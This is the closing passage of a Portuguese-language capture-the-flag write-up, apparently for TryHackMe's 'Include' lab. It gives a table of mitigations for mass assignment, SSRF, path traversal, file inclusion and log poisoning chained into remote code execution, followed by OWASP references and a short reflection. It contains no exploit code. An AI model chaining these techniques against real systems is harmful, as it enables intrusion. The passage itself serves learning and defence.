| Mass Assignment | Permitir alterações apenas em campos autorizados; evitar caminhos de objeto controlados pelo cliente |
| Autorização com truthy | Validar tipos e verificar papéis/permissões no servidor |
| SSRF | Restringir destinos, esquemas, redirecionamentos e acesso a redes internas/localhost |
| Path Traversal | Usar identificadores e allowlists de arquivos; resolver e validar o caminho canônico |
| File Inclusion | Não incluir arquivos escolhidos livremente pelo usuário; servir imagens como dados |
| Log Poisoning → RCE | Impedir inclusão de logs, restringir permissões e não interpretar conteúdo não confiável como PHP |

### Referências e posts relacionados

- [TryHackMe — Include](https://tryhackme.com/room/include)
- [OWASP — SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [OWASP — Path Traversal Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Path_Traversal_Prevention_Cheat_Sheet.html)
- [Injectics — SQL Injection, Stacked SQLi e SSTI no Twig](/notes/injectics-sqli-stacked-ssti-twig-rce/)
- [Operation Promotion — SQLi, IDOR e Command Injection](/notes/operation-promotion-sqli-idor-rce-bcrypt-sudo-find/)

Este foi um bom exercício para ligar os conceitos estudados: não bastava descobrir uma vulnerabilidade; era preciso entender **o que ela permitia fazer** e como combiná-la com a próxima.
